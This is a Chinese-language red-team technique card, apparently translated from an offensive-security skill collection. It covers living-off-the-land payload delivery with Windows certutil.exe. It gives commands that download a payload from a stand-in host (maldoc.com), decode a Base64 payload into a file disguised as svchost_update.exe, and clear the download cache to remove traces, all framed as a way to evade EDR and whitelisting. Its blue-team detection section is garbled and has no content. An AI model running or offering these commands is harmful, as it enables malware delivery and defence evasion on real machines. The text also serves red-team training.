---
name: certutil-download-execution
title: 通过 Certutil 下载并解码 Payload
description: 利用 Windows 原生二进制文件 `certutil.exe` 下载恶意 Payload，并可选择性地解码 Base64 编码文件，作为离地生存（Living-off-the-Land，LotL）技术。本技能详细说明攻击者如何绕过应用程序白名单并获取第二阶段植入体。
platforms: [all]
severity_hint: 按实际影响评估（原难度：basic）
tags: [lolbas, certutil, ingress-tool-transfer, defense-evasion, red-teaming, living-off-the-land]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/living-off-the-land/certutil-download-execution/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 通过 Certutil 下载并解码 Payload

## 使用场景
- 在红队演练或后利用阶段，当你已获得命令执行权限，并需要将 Payload 传输到目标系统时。
- 当 `Invoke-WebRequest` 或 `bitsadmin` 等标准工具被 EDR 解决方案阻断或高度监控时。
- 通过下载一个无害的 Base64 编码文件并使用 Windows 原生工具在本地解码，从而规避网络特征检测。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：基础的入口工具传输

```cmd
# 概念：使用 certutil.exe 通过 HTTP 获取文件 # -urlcache：缓存该 URL。-split：拆分嵌入的 ASN.1 元素并保存到文件。-f：强制覆盖。
certutil.exe -urlcache -split -f "http://maldoc.com/payload.exe" C:\Windows\Temp\updater.exe
```

### 阶段 2：通过 Base64 实现防御规避

```bash
# base64 raw_payload.exe > payload.b64
```

### 阶段 3：在目标上下载并解码

```cmd
# certutil.exe -urlcache -split -f "http://maldoc.com/payload.b64" C:\Windows\Temp\payload.b64

# certutil.exe -decode C:\Windows\Temp\payload.b64 C:\Windows\Temp\svchost_update.exe
```

### 阶段 4：清理痕迹

```cmd
# certutil.exe -urlcache -split -f "http://maldoc.com/payload.exe" delete
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Attempt Download ] --> B{Blocked by AV/EDR? ]}
    B -->|Yes| C[Use Base64 Encoding ]
    B -->|No| D[Execute Payload ]
    C --> E[Decode & Execute ]
```

## 🔵 蓝队检测与防御
- **监控 certutil.exe 执行**：**检查命令行参数**：**EDR 模式匹配**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Certutil 下载执行 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- LOLBAS Project：[Certutil.exe](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- MITRE ATT&CK：[T1105 - Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/living-off-the-land/certutil-download-execution/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
